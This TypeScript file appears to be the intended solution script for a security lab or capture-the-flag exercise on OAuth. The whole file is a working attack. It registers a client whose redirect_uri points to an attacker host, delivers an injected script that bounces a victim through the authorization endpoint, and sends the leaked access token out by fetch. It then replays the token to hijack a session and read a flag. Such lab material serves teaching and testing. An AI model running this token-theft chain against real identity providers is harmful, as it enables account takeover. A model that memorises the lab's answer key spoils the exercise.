import { assert, type Ctx } from '../../cli/harness.ts';
const deliver = async (c: Awaited<ReturnType<Ctx['enter']>>, page: string, url?: string) => {
  await c.post('/exploit-server', { html: page });
  return c.post('/exploit-server/deliver', url ? { url } : {});
};
const steal = async (c: Awaited<ReturnType<Ctx['enter']>>, client: string, scope: string) => {
  const uri = 'https://exploit.attacker.example/exploit';
  await c.req('/site/clients', {
    method: 'POST',
    headers: { 'x-lab-host': 'id.sso.example' },
    body: JSON.stringify({ client_id: client, redirect_uri: uri }),
  });
  const res = await deliver(
    c,
    "<script>if(location.hash){fetch('/c?'+location.hash.slice(1))}else{location.href='https://id.sso.example/authorize?client_id=" +
      client +
      '&scope=' +
      encodeURIComponent(scope) +
      '&redirect_uri=' +
      encodeURIComponent(uri) +
      "'}</script>",
  );
  const all = [...res.text.matchAll(/access_token=([0-9a-f]+)/g)];
  return all.at(-1)![1]!;
};

export default async function intended(ctx: Ctx) {
  const c = await ctx.enter('u_student1');
  assert((await c.get('/workbench')).status === 200, 'workbench page renders');
  const r = await c.post('/site/api/mobile/session', {
    access_token: await steal(c, 'northwind-helper', 'openid profile'),
  });
  assert(
    r.text.includes(ctx.flag('u_student1')),
    'exploit must reveal this tenant flag: ' + r.text.slice(0, 600),
  );
}
